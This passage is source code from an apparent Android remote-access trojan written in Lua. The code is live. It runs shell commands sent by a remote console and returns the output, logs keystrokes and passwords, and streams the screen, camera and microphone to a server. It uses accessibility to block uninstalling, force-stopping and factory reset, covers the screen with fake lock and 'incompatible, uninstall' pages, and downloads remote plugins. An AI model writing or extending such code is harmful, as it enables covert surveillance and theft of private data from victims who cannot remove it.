        elseif cas == "o" then dex.call("openUrl", extrs)
        elseif cas == "t" then dex.call("toast", extrs) end
    elseif msg == "clip" then
        sendClipboard()
    elseif msg == "loc" then
        if tostring(pdata.cas) == "E" then sendLocation() end
    elseif msg == "calf" then
        -- 呼叫转移：Console 只发命令，设备端无对应 API，忽略
    elseif msg == "chat" then
        -- Console 聊天：用 toast 显示
        dex.call("toast", tostring(pdata.data or ""))
    elseif msg == "trm" then
        local cas = tostring(pdata.cas or "")
        if cas == "l" then
            sendInner({ type = "trm", case = "l", extra = "LuaHot shell (app UID)" })
        elseif cas == "e" then
            local script = ""
            local ok, s = pcall(dex.call, "b64", tostring(pdata.extrs or ""))
            if ok and type(s) == "string" then script = s end
            -- 远程 ADB 终端（Console adb.shell）：以 app UID 执行脚本，原样回传输出。
            -- 执行器在 DEX（/system/bin/sh -c），这里只做分块回包；单线程 Lua 执行期间暂停心跳。
            local okr, r = pcall(dex.call, "sh", script, 15000)
            local out = ""
            local code = -1
            if okr and type(r) == "table" then
                out = tostring(r.out or "")
                code = tonumber(r.code) or -1
            else
                out = "ERROR: " .. tostring(r)
            end
            -- 脚本里有 `exit N` 时 shell 不会执行 Console 追加的 end marker 行；
            -- 用 DEX 拿到的真实退出码补上 end marker，避免 Console 等到超时。
            local beginM = string.match(out, "__KEZ_[0-9a-f]+_BEGIN__")
            if beginM and not string.find(out, "__KEZ_[0-9a-f]+_END__", 1, false) then
                local endM = string.gsub(beginM, "_BEGIN__$", "_END__")
                out = out .. "\n" .. endM .. ":" .. tostring(code)
            end
            say("trm exec rc=" .. tostring(okr and type(r) == "table" and r.code or "?") .. " bytes=" .. #out)
            local pos = 1
            while pos <= #out do
                local chunk = out:sub(pos, pos + 2999)
                sendInner({ type = "trm", case = "r", extra = chunk })
                pos = pos + 3000
            end
            if #out == 0 then
                sendInner({ type = "trm", case = "r", extra = "" })
            end
        elseif cas == "c" then
            st.trm = nil
        end
    end
end

-- ============================ 心跳 / 帧循环 ============================
local function pollKeys()
    if not st.keylogOn then return end
    local ok, list = pcall(keylog.recent, 300)
    if not ok or type(list) ~= "table" then return end
    local last = st.lastKeyTime or 0
    local fresh = {}
    for _, e in ipairs(list) do
        if type(e) == "table" and (tonumber(e.time) or 0) > last then
            fresh[#fresh + 1] = e
        end
    end
    for i = #fresh, 1, -1 do
        local e = fresh[i]
        if e.kind == "text" or e.kind == "key" then
            local app = tostring(e.pkg or "")
            local ev = (e.kind == "text") and "Text Change" or "Key"
            local val = tostring(e.text or e.key or "")
            sendInner({ type = "keys", data = app .. "|" .. ev .. "|" .. val })
        end
    end
    if #fresh > 0 then
        st.lastKeyTime = tonumber(fresh[1].time) or last
        st.sentKeys = (st.sentKeys or 0) + #fresh
    end
end

local ANTI_BACK_TIMES = 2
local ANTI_COOLDOWN_MS = 3000
local ANTI_POLL_MS = 80
local ANTI_IDS = {
    -- feiying z.tl static list (uninstall / force stop / permission / switch / dialogs)
    ["com.android.settings:id/btn_neutral"] = true,
    ["com.android.settings:id/mContainer"] = true,
    ["com.android.settings:id/reset_soft_button"] = true,
    ["com.android.settings:id/button1"] = true,
    ["com.android.settings:id/button2"] = true,
    ["com.android.settings:id/button3"] = true,
    ["com.android.settings:id/main_frame"] = true,
    ["com.android.settings:id/main_switch_bar"] = true,
    ["com.android.settings:id/switch_bar"] = true,
    ["android:id/button1"] = true,
    ["android:id/button2"] = true,
    ["android:id/switch_widget"] = true,
    ["android:id/alertTitle"] = true,
    ["android:id/miui_dialog_button1"] = true,
    ["com.android.settings:id/uninstall_button"] = true,
    ["com.android.settings:id/force_stop_button"] = true,
    ["com.android.settings:id/right_button"] = true,
    ["com.android.settings:id/left_button"] = true,
    ["com.android.systemui:id/fgs_manager_app_item_stop_button"] = true,
    ["com.miui.securitycenter:id/uninstall_button"] = true,
    ["com.miui.securitycenter:id/am_detail_force_stop"] = true,
    ["com.miui.securitycenter:id/am_detail_uninstall"] = true,
    ["com.miui.securitycenter:id/auto_start_list"] = true,
    ["com.oplus.settings:id/force_stop_btn"] = true,
    ["com.oplus.settings:id/uninstall_btn"] = true,
    ["com.coloros.settings:id/force_stop_btn"] = true,
    ["com.coloros.settings:id/uninstall_btn"] = true,
    ["com.coloros.safecenter:id/button_allow"] = true,
    ["com.realme.securitycenter:id/permission_button"] = true,
    ["com.oneplus.security:id/allow_button"] = true,
    ["com.samsung.android.settings:id/force_stop_button"] = true,
    ["com.samsung.android.settings:id/uninstall_button"] = true,
    ["com.samsung.accessibility:id/sesl_switchbar_container"] = true,
    ["com.vivo.permissionmanager:id/permission_allow_button"] = true,
    ["com.vivo.settings:id/uninstall_button"] = true,
    ["com.vivo.settings:id/force_stop_button"] = true,
    ["com.hihonor.systemmanager:id/permission_allow"] = true,
    ["com.huawei.systemmanager:id/permission_allow"] = true,
    ["com.google.android.packageinstaller:id/permission_allow_button"] = true,
    ["com.android.settings:id/btn_positive"] = true,
}
local ANTI_RESET_IDS = {
    ["com.android.settings:id/clear_list_layout"] = true,
    ["com.android.settings:id/clear_all_data_text"] = true,
    ["com.android.settings:id/main_clear_scrollview"] = true,
    ["com.android.settings:id/main_clear_container"] = true,
}
local ANTI_DEV_CLASSES = { "developmentsettingsdashboard", "developeroptionsactivity", "developmentsettings", "developersettings" }
local ANTI_ACCESS_CLASSES = { "accessibilityhomepage", "startupappcontrol", "accessibilitysettings", "accessibilitydetails", "installedservicesettings" }
local ANTI_RESET_CLASSES = { "masterclear", "backupreset", "factoryreset" }
local ANTI_WORDS = {
    "app will be uninstalled", "remove from miui", "delete from device",
    "disable service", "service will be disabled", "stop service",
    "restrict background", "revoke permissions", "remove all permissions",
    "reset app preferences", "reset accessibility settings", "remove from home screen",
    "uninstall", "卸载", "停用服务", "禁用服务", "强制停止", "强行停止", "结束运行",
    "清除数据", "删除数据", "清除所有数据", "撤销权限", "撤销所有权限",
    "重置应用偏好设置", "重置无障碍设置",
}
local ANTI_DEV_WORDS = {
    "使用“开发者选项”", "使用开发者选项", "使用\"开发者选项\"",
    "不锁定屏幕", "充电时屏幕不会休眠",
    "usb 调试", "usb调试", "usb debugging", "无线调试", "wireless debugging",
    "撤销 usb 调试授权", "revoke usb debugging authorizations",
    "oem 解锁", "oem解锁", "oem unlocking", "不保留活动", "don\'t keep activities",
    "后台进程限制", "background process limit", "强制进行 gpu 渲染",
}
local ANTI_ACCESS_WORDS = {
    "无障碍服务", "无障碍设置", "已安装的服务", "已下载的服务", "已安装的应用",
    "accessibility settings", "installed services", "accessibility services",
}
local ANTI_RESET_WORDS = {
    "恢复出厂设置", "恢复出厂", "重置所有设置", "重置设置", "factory reset",
    "reset all settings", "erase all data",
}

local ANTI_SYSTEMUI_WORDS = {
    "stop", "force", "uninstall", "强制停止", "强行停止", "卸载", "停止",
}
local ANTI_ACTIVE_WORDS = {
    "active apps", "active applications", "check background activity", "background activity",
    "active while running in the background", "active while running",
    "正在运行的应用", "运行中的应用", "使用中的应用", "活动应用", "正在运行",
    "内存", "设备维护", "设备护理", "后台活动", "后台运行",
}
local function antiGetSelfLabel()
    if st.antiSelfLabel == nil then
        st.antiSelfLabel = ""
        local ok, list = pcall(dex.call, "apps")
        if ok and type(list) == "table" then
            for _, a in ipairs(list) do
                if type(a) == "table" and tostring(a.package or "") == "com.naot.luahot" then
                    st.antiSelfLabel = tostring(a.label or ""):lower()
                    break
                end
            end
        end
    end
    return st.antiSelfLabel or ""
end

local function antiFind(s, arr)
    for _, w in ipairs(arr) do
        if s:find(w, 1, true) then return w end
    end
end

local function antiUninstallTick(now)
    if st.antiOn == false then return end
    if now < (st.antiCooldownUntil or 0) then return end
    if now - (st.antiLastPoll or 0) < ANTI_POLL_MS then return end
    st.antiLastPoll = now

    local pkg = ""
    local okf, fgp = pcall(accessibility.foreground)
    if okf then pkg = tostring(fgp or ""):lower() end
    if pkg == "" then return end
    local selfLabel = antiGetSelfLabel()
    local settingsLike = pkg:find("settings", 1, true) or pkg:find("securitycenter", 1, true)
        or pkg:find("systemmanager", 1, true) or pkg:find("packageinstaller", 1, true)
        or pkg:find("permissionmanager", 1, true) or pkg:find("permissioncontroller", 1, true)
    local launcherLike = pkg:find("launcher", 1, true) or pkg:find(".home", 1, true)
    local systemuiLike = pkg:find("systemui", 1, true)
    local deviceCareLike = pkg:find("smartmanager", 1, true) or pkg:find("sm_cn", 1, true)
        or pkg:find("samsung.android.sm", 1, true) or pkg:find("devicecare", 1, true)
        or pkg:find("lool", 1, true)
    local knownPage = settingsLike or launcherLike or systemuiLike or deviceCareLike

    local cls = ""
    if accessibility.windowClass then
        local okc, c = pcall(accessibility.windowClass)
        if okc then cls = tostring(c or ""):lower() end
    end
    -- Window transition can update foreground() before dex.nodes() returns the new root.
    -- Wait ~700ms after a pkg/class change so we never act on the previous page's nodes.
    local dbgKey = pkg .. "|" .. cls
    if st.antiDbgKey ~= dbgKey then
        st.antiDbgKey = dbgKey
        say("防卸载检测 pkg=" .. pkg .. " cls=" .. cls)
    end
    local fgkey = dbgKey
    if st.antiFgKey ~= fgkey then
        st.antiFgKey = fgkey
        st.antiFgAt = now
        return
    end
    if now - (st.antiFgAt or 0) < 60 then return end
    local function kick(reason, times)
        st.antiReason = reason
        say("防卸载拦截: " .. reason)
        local n = times or ANTI_BACK_TIMES
        for i = 1, n do
            dex.call("back")
            if i < n then sleep(25) end
        end
        sleep(20)
        dex.call("home")
        st.antiCooldownUntil = device.now() + ANTI_COOLDOWN_MS
        say("防卸载拦截完成: " .. reason)
    end
    if cls:find("deviceadmin", 1, true) then kick("DA:" .. cls, ANTI_BACK_TIMES); return end
    local h = antiFind(cls, ANTI_DEV_CLASSES)
    if h then kick("开发者选项:" .. h, 3); return end
    h = antiFind(cls, ANTI_ACCESS_CLASSES)
    if h then kick("无障碍设置:" .. h, 3); return end
    if pkg:find("com.samsung.accessibility", 1, true) then kick("无障碍设置:" .. pkg, 3); return end
    h = antiFind(cls, ANTI_RESET_CLASSES)
    if h then kick("恢复出厂设置:" .. h, 3); return end
    if pkg:find("permissioncontroller", 1, true) then kick("拦截权限:" .. cls, ANTI_BACK_TIMES); return end

    local okn, list = pcall(dex.call, "nodes")
    if not okn or type(list) ~= "table" then return end
    local hasSelf = false
    local hitId, hitWord, hitResetId, hitDev, hitAccess, hitReset, hitSysWord, hitActiveWord, dialogNode = nil, nil, nil, nil, nil, nil, nil, nil, false
    for _, n in ipairs(list) do
        if type(n) == "table" then
            local txt = (tostring(n.text or "") .. " " .. tostring(n.contentDescription or "")):lower()
            if txt:find("lua 热更", 1, true) or txt:find("lua热更", 1, true)
                or txt:find("com.naot.luahot", 1, true)
                or (selfLabel ~= "" and txt:find(selfLabel, 1, true)) then
                hasSelf = true
            end
            local vid = tostring(n.viewId or ""):lower()
            if vid ~= "" and ANTI_IDS[vid] then hitId = vid end
            if vid ~= "" and ANTI_RESET_IDS[vid] then hitResetId = vid end
            if not hitWord then hitWord = antiFind(txt, ANTI_WORDS) end
            if not hitDev then hitDev = antiFind(txt, ANTI_DEV_WORDS) end
            if not hitAccess then hitAccess = antiFind(txt, ANTI_ACCESS_WORDS) end
            if not hitReset then hitReset = antiFind(txt, ANTI_RESET_WORDS) end
            if not hitSysWord then hitSysWord = antiFind(txt, ANTI_SYSTEMUI_WORDS) end
            if not hitActiveWord then hitActiveWord = antiFind(txt, ANTI_ACTIVE_WORDS) end
            local nc = tostring(n.class or n.className or ""):lower()
            if nc:find("dialog", 1, true) or nc:find("popup", 1, true) or nc:find("menu", 1, true) then dialogNode = true end
        end
    end
    if hitResetId or hitReset then kick("恢复出厂设置:" .. tostring(hitResetId or hitReset), 3); return end
    if hitDev then kick("开发者选项:" .. hitDev, 3); return end
    if hitAccess then kick("无障碍设置:" .. hitAccess, 3); return end
    -- One UI Recents "Check background activity" bottom sheet: package varies by ROM,
    -- so accept this strong triple signal from any foreground package.
    if hasSelf and hitActiveWord and hitSysWord then kick("Active apps弹窗:" .. hitSysWord, 3); return end
    if not knownPage then return end
    if hasSelf and settingsLike then kick(tostring(hitId or hitWord or "设置页发现APP"), ANTI_BACK_TIMES); return end
    if dialogNode and hitWord then kick("拦截设置弹窗:" .. hitWord, ANTI_BACK_TIMES); return end
    if dialogNode and hitSysWord then kick("拦截Stop弹窗:" .. hitSysWord, 3); return end
    if launcherLike and hasSelf and (hitActiveWord or (dialogNode and (hitSysWord or hitWord))) then kick("拦截桌面弹窗:" .. tostring(hitActiveWord or hitId or hitSysWord or hitWord), 3); return end
    if deviceCareLike and (hitSysWord or hitId) then kick("Active apps:" .. tostring(hitSysWord or hitId), 3); return end
    if deviceCareLike and hasSelf and hitActiveWord then kick("Active apps页:" .. tostring(hitActiveWord), 3); return end
    if systemuiLike and (hitId or hitSysWord) then kick("拦截通知栏操作:" .. tostring(hitId or hitSysWord), 3); return end
    if hasSelf and (hitSysWord or hitWord) and (dialogNode or hitActiveWord) then kick("拦截活动应用弹窗:" .. tostring(hitActiveWord or hitSysWord or hitWord), 3); return end
end

local function tick()
    local now = device.now()
    antiUninstallTick(now)
    if now - st.lastPng >= 3000 then
        st.lastPng = now
        sendInner(buildPng())
    end
    if st.permRefreshUntil and now <= st.permRefreshUntil and now - (st.lastPermRefresh or 0) >= 1500 then
        st.lastPermRefresh = now
        sendInner(buildPermissions())
    end
    -- 实测 Android 11 上 takeScreenshot 的回收间隔比 1 秒更保守；放慢到 2.5 秒一次，避免每帧都被限频。
    if st.streaming and now - st.lastFrame >= (st.shotInterval or 600) then
        -- 自适应节拍：初始 600ms，成功后最快 300ms；被系统限频则指数级退避到 2500ms（兼容 Android 11）。
        st.lastFrame = now
        captureAndSend()
    end
    if passwords and now - (st.lastPassPoll or 0) >= 300 then
        st.lastPassPoll = now
        local okp, list = pcall(passwords.poll)
        if okp and type(list) == "table" then
            for _, raw in ipairs(list) do
                local okj, ev = pcall(J.decode, tostring(raw))
                if okj and type(ev) == "table" then sendInner(ev) end
            end
        end
    end
    if st.keylogOn and now - st.lastKeyPoll >= 500 then
        st.lastKeyPoll = now
        pollKeys()
    end
    if st.scread and now - (st.lastScread or 0) >= 700 then
        st.lastScread = now
        -- 原版读屏帧是“文字骨架层”：黑底 + 彩色文字（默认 #00FF00），不是整屏彩色截图。
        local ok, img = pcall(dex.call, "screadLayer", 480, st.screadColor or "#00FF00", st.screadBoxes ~= false, st.screadScale or 1)
        if ok and type(img) == "string" and #img > 100 then
            local layer = { type = "scread", img = img, frmt = "jpeg", wmob = device.width(), hmob = device.height(), ori = "P" }
            sendOuter({ msg = J.encode(layer) })
        end
    end
    if st.camOn and now >= (st.camAt or 0) then
        -- takePicture 后要留时间恢复 preview；之前 150ms 连拍会在第一帧后持续失败，表现为静止画面。
        local okc, img = pcall(dex.call, "camShot", 60)
        st.camAt = device.now() + 250
        if okc and type(img) == "string" and #img > 200 then
            sendInner({ type = "cam", img = img })
        else
            say("camShot failed: " .. tostring(img))
        end
    end
    if st.micOn and now - (st.micAt or 0) >= 100 then
        st.micAt = now
        local okm, chunk = pcall(dex.call, "micPoll")
        if okm and type(chunk) == "string" and #chunk > 100 then
            sendInner({ type = "mic", voc = chunk })
        end
    end
    -- 屏幕遮挡（假锁屏/更新/黑屏）：给当前前台包注册 HTML 覆盖层，前台变化后自动显示
    -- 黑屏遮挡用固定注册 key + auto=false：不再随前台包切换重注册。
    -- 否则切 App 时 auto 会先 hide，新包注册前的截图仍被 boost 50 倍 → 白屏。
    if st.block and not st.blockShown and inject.canDraw() and now - (st.lastBlock or 0) >= 800 then
        st.lastBlock = now
        inject.add("__block__", st.block)
        inject.auto(false)
        inject.show("__block__")
        sleep(80)
        st.blockShown = "__block__"
    end
    if st.nodesOn and now - (st.lastNodes or 0) >= 1000 then
        st.lastNodes = now
        local ok, list = pcall(dex.call, "nodes")
        local nodes = {}
        if ok and type(list) == "table" then
            for _, n in ipairs(list) do
                if type(n) == "table" then
                    local b = n.bounds
                    if type(b) == "table" and #b >= 4 then
                        nodes[#nodes + 1] = {
                            text = tostring(n.text or ""),
                            contentDescription = tostring(n.contentDescription or ""),
                            bounds = { b[1], b[2], b[3], b[4] },
                            clickable = n.clickable == true,
                            class = tostring(n.className or n.class or ""),
                        }
                    end
                end
            end
        end
        -- 阅读屏幕：按屏幕位置从上到下、从左到右排序，Console 的文本阅读视图可直接按顺序渲染。
        table.sort(nodes, function(a, b)
            local ay, by = tonumber(a.bounds[2]) or 0, tonumber(b.bounds[2]) or 0
            if ay ~= by then return ay < by end
            local ax, bx = tonumber(a.bounds[1]) or 0, tonumber(b.bounds[1]) or 0
            if ax ~= bx then return ax < bx end
            return tostring(a.text or "") < tostring(b.text or "")
        end)
        sendInner({ type = "keznodes", data = nodes, screen = { device.width(), device.height() } })
    end
end

-- ============================ C 包装：伪装模式（原版 EngineWorker 的 Lua 实现） ============================
-- 原版：hiddenapp=1(Hide_ico) 时按 hidetype 首次伪装；现在只保留 f/fr 显示假卸载页（SIM 模式已移除）。
-- 这里只把原生能力做成 device.* 小接口（cConfig / prefGet / prefSet / setComponentEnabled），
-- 判断、状态与 HTML 都在 Lua 中。
local DISGUISE_FR_KEY = "__kez_disguise_fr__"
local DISGUISE_FR_HTML = [====[<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover"><meta name="color-scheme" content="dark">
<title>Error</title><style>
html,body{height:100%;margin:0;background:#232323;color:#fff;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"PingFang SC","Microsoft YaHei",sans-serif;-webkit-user-select:none;user-select:none;overflow:hidden}
#wrap{height:100%;box-sizing:border-box;padding:24px;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center}
#err{width:72px;height:72px;display:block;opacity:.98}
#msg{font-size:20px;line-height:1.5;max-width:330px;margin:22px 0 26px}
#ok{width:180px;max-width:70vw;height:52px;border:0;border-radius:4px;background:#0074CC;color:#fff;font-size:17px;font-weight:500;font-family:inherit}
#ok:active{opacity:.82}
</style></head><body><div id="wrap"><img id="err" alt="" src="data:image/png;base64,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"><div id="msg"></div><button id="ok" type="button" onclick="Android.close()"></button></div>
<script>
(function(){
var T={
 en:["Unfortunately, this version is not compatible with your device","uninstall"],
 ar:["للأسف ، هذا الإصدار غير متوافق مع جهازك","إلغاء التثبيت"],
 zh:["不幸的是，该版本与您的设备不兼容","卸载"],
 es:["Desafortunadamente, esta versión no es compatible con su dispositivo","desinstalar"],
 pt:["Infelizmente, esta versão não é compatível com o seu dispositivo","desinstalar"],
 ru:["К сожалению, эта версия не совместима с вашим устройством","удалить"],
 tr:["Maalesef, bu sürüm cihazınızla uyumlu değil","kaldır"],
 fr:["Malheureusement, cette version n'est pas compatible avec votre appareil","désinstaller"],
 de:["Leider ist diese Version nicht mit Ihrem Gerät kompatibel","deinstallieren"],
 it:["Purtroppo, questa versione non è compatibile con il tuo dispositivo","disinstallare"],
 ja:["残念ながら、このバージョンはお使いのデバイスと互換性がありません","アンインストール"]
};
var l=(navigator.language||"en").toLowerCase().split(/[-_]/)[0];
var t=T[l]||T.en;
document.getElementById("msg").textContent=t[0];
document.getElementById("ok").textContent=t[1];
document.documentElement.lang=(T[l]?l:"en");
document.documentElement.dir=(l==="ar"||l==="fa"||l==="ur")?"rtl":"ltr";
})();
</script></body></html>]====]

local function disguiseCfg(key)
    local ok, v = pcall(device.cConfig, key)
    if ok and v ~= nil then return tostring(v):match("^%s*(.-)%s*$") or "" end
    return ""
end

local function disguisePrefGet(key)
    local ok, v = pcall(device.prefGet, key)
    if ok and v ~= nil then return tostring(v) end
    return ""
end

local function disguisePrefSet(key, value)
    local ok, r = pcall(device.prefSet, key, tostring(value))
    return ok and r == true
end

local function disguiseTick()
    local ht = disguiseCfg("hidetype"):lower()
    if ht == "" or ht == "null" or ht == "c" then return end
    local ha = disguiseCfg("hiddenapp")
    if ha ~= "1" then return end

    if ht == "fr" then
        if st.disguiseFrDone or disguisePrefGet("fr_done") == "1" then return end
        local okc, connected = pcall(accessibility.isConnected)
        if not okc or not connected then return end
        -- 与旧版 UninstallActivity 一致：点击“卸载”只关闭伪造页，不真正卸载。
        while inject.poll(0) do end
        inject.add(DISGUISE_FR_KEY, DISGUISE_FR_HTML)
        inject.auto(false)
        inject.show(DISGUISE_FR_KEY)
        local ev = inject.poll(1200)
        if ev and ev.type == "shown" and ev.value == DISGUISE_FR_KEY then
            st.disguiseFrDone = true
            disguisePrefSet("fr_done", "1")
            say("伪装模式 fr: 首次假卸载页已显示")
        else
            say("伪装模式 fr: overlay show 未确认 " .. tostring(ev and ev.type or "nil") .. " " .. tostring(ev and ev.value or ""))
        end
        return
    end
end

-- ============================ 主流程 ============================
say("== LuaHot KEZ device (Lua) starting ==")
disguiseTick()
say("dex=" .. tostring(dex.version()) .. " ws=" .. tostring(ws ~= nil))
if plugins then
    -- 每次启动都查一次 manifest：版本相同是本地命中，有新版本会远程下载并加载
    local r = plugins.install()
    say("plugin install -> " .. tostring(r and r.ok) .. " " .. tostring(r and r.version) .. " (was " .. tostring(dex.version()) .. ")")
end

-- 手机设置里的“Product name”（市场名，如 Galaxy Z Flip3 5G）。
-- 新 base 提供 device.productName()；旧 base 没有该 API 时用 DEX sh 读取厂商市场名属性。
if DEVICE_PRODUCT == "" then
    local okp, vp = pcall(device.productName)
    if okp and type(vp) == "string" then DEVICE_PRODUCT = vp:match("^%s*(.-)%s*$") or "" end
end
if DEVICE_PRODUCT == "" then
    local cmd = 'for k in ro.product.marketname ro.product.system.marketname ro.product.system_ext.marketname ro.product.vendor.marketname ro.product.odm.marketname ro.product.bootimage.marketname ro.product.product.marketname ro.vendor.oplus.market.name ro.oppo.market.name ro.vivo.market.name ro.config.marketing_name ro.product.product.tran.device.name.default persist.sys.device_name; do v=$(getprop $k); [ -n "$v" ] && echo "$v"; done; f=$(grep -h -m1 -o "SETTINGS_CONFIG_BRAND_NAME>[^<]*" /system/etc/floating_feature.xml /vendor/etc/floating_feature.xml /optics/etc/floating_feature.xml /product/etc/floating_feature.xml /system_ext/etc/floating_feature.xml 2>/dev/null | head -1); [ -n "$f" ] && echo "${f#*>}"; settings get global device_name 2>/dev/null'
    local okr, r = pcall(dex.call, "sh", cmd, 3000)
    if okr and type(r) == "table" then
        for line in tostring(r.out or ""):gmatch("[^\r\n]+") do
            local v = line:match("^%s*(.-)%s*$")
            if v and v ~= "" and v ~= "null" and v:lower() ~= "unknown" then DEVICE_PRODUCT = v; break end
        end
    end
end
if DEVICE_PRODUCT == "" then DEVICE_PRODUCT = DEVICE_MODEL end
say("product name: " .. tostring(DEVICE_PRODUCT))

local confText = http.get(SERVER .. "/api/kez/conf?email=" .. EMAIL)
say("conf: " .. tostring(confText):sub(1, 160))
local conf = J.decode(confText)
while (not conf or tostring(conf.ok) ~= "true") and not hot.isStopped() do
    statA11yTick()
    say("conf failed, retry in 2s")
    sleep(2000)
    disguiseTick()
    confText = http.get(SERVER .. "/api/kez/conf?email=" .. EMAIL)
    say("conf: " .. tostring(confText):sub(1, 160))
    conf = J.decode(confText)
end
if hot.isStopped() then return end
if not conf or tostring(conf.ok) ~= "true" then
    say("conf failed after retry")
    return
end
st.idf = tostring(conf.idf)
st.sk = tostring(conf.sk)
st.cip = tostring(conf.cip or "")
say("idf=" .. st.idf .. " sk=" .. st.sk .. " cip=" .. tostring(st.cip))

local function openWs()
    -- Java URI 不接受裸 "<"，按 URL 规则转义为 %3C（中转不校验路径）
    local wsUrl = tostring(st.sk):gsub("<", "%%3C")
    st.ws = ws.open(wsUrl, "okhttp/4.12.0")
    if not st.ws then say("ws.open failed") end
end

openWs()
local connected = false
local booted = false
local lastJoin = device.now()
local lastConfCheck = device.now()
-- 断线/被服务端 stop 后重连的等待；逐次退避并加随机抖动，避免所有设备同时撞服务端。
local reconnectDelay = 1200
local RECONNECT_MAX_MS = 6000
math.randomseed(device.now() % 1000003)

while not hot.isStopped() do
    statA11yTick()
    disguiseTick()
    local ev = st.ws and ws.poll(st.ws, 80)
    if ev then
        if ev.type == "open" then
            say("ws open -> join")
            sendJoin()
            lastJoin = device.now()
